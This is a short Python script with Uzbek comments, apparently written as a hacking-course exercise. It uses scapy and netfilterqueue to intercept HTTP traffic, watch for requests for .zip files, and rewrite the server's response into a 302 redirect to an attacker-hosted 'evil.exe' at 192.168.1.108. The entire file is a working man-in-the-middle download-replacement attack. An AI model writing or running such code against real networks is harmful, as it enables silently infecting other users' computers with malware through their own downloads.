#!/usr/bin/env python
import scapy.all as scapy
import netfilterqueue
ack_list=[]
try:
    def set_load(packet,load):
        packet[scapy.Raw].load =load  # raw dagi load polyasini biz beradigan load da almashtiradi
        del packet[scapy.IP].len    # uzunligi ochiradi keyin scaoy qaytadan hisoblaydi
        del packet[scapy.IP].chksum  # chksum = paketni borayotgan va kelayotga vaqtlarini tekshiradi
        del packet[scapy.TCP].chksum
        return packet
    def process_packet(packet):
        scapy_packet = scapy.IP(packet.get_payload())  # malumotlarinioqiydigan qilib korsatadi
        if scapy_packet.haslayer(scapy.Raw)  and scapy_packet.haslayer(scapy.TCP):  # agar shu qatlamalr bolsa
            if scapy_packet[scapy.TCP].dport == 80:    #http sorovini ushlayapmiz
                # if ".zip" in scapy_packet[scapy.Raw].load.decode():
                if b".zip" in scapy_packet[scapy.Raw].load and b"192.168.1.108" not in scapy_packet[scapy.Raw].load:
                # agar zip fayli load polyasidan bolsa va u shu ip dan kelmasa  uni chiqar
                    print("[+] Zip ")
                    ack_list.append(scapy_packet[scapy.TCP].ack)    # uni ack raqamini saqlab qoy yodda saqla
            elif scapy_packet[scapy.TCP].sport == 80:  # javob paketini tutamiz
                if scapy_packet[scapy.TCP].seq in ack_list:     #agar osha ack raqamini topsang
                    ack_list.remove(scapy_packet[scapy.TCP].seq)
                    print("Changing")
                    modified_packet = set_load(packet,b"HTTP/1.1 302 Found\nLocation: http://192.168.1.108/evile%20files/evil.exe\n\n")
                    # scapy_packet[scapy.Raw].load=b"HTTP/1.1 301 Moved Permanently\nLocation: http://192.168.1.108/evile%20files/evil.exe\n\n"
                    # http 301 qoniniyati bilan uni yonaltir
                    packet.set_payload(bytes(modified_packet)) # paketlarni oqib bolmaydigan avvalgi byt holiga kelitadir

        packet.accept()
    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0, process_packet)
    queue.run()
except KeyboardInterrupt:
    print("Quitting.............")